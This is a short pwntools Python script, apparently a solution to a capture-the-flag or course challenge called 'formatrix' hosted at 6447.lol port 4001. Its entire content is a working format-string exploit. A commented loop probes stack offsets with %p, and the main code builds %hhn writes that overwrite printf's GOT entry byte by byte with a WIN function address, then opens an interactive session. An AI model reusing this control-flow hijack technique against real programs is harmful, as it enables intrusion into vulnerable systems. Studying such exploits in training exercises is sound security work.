from pwn import *

host = "6447.lol"
port = "4001"
local = "./formatrix"

p = remote(host, port)
# p = process(local)

# context.log_level = "error"
# for i in range(140):
# 	p = process("./formatrix")
	
# 	p.sendlineafter(b"You say:", b'A' * 8 + f' %{i}$p'.encode())
# 	print(f'{i} ' + p.recvline().decode().strip())
# 	p.close()

WIN = 0x4011d6
PRINTF_GOT = 0x403580

stack_ptr = 133 + 11
fmt = f'%{0xd6}c%{stack_ptr}$hhn'
fmt += f'%{(0x11 - 0xd6) & 0xff}c%{stack_ptr + 1}$hhn'
fmt += f'%{(0x40 - 0x11) & 0xff}c%{stack_ptr + 2}$hhn'
fmt += f'%{(0x00 - 0x40) & 0xff}c%{stack_ptr + 3}$hhn'
fmt += f'%{stack_ptr + 4}$hhn'
fmt += f'%{stack_ptr + 5}$hhn'
fmt += f'%{stack_ptr + 6}$hhn'
fmt += f'%{stack_ptr + 7}$hhn'
print(fmt)
print(len(fmt))
payload = fmt.ljust(88).encode()
fmt_dest = p64(PRINTF_GOT) + p64(PRINTF_GOT + 1) + p64(PRINTF_GOT + 2) + p64(PRINTF_GOT + 3) + p64(PRINTF_GOT + 4) + p64(PRINTF_GOT + 5) + p64(PRINTF_GOT + 6) + p64(PRINTF_GOT + 7)
payload += fmt_dest
p.sendline(payload)

p.interactive()
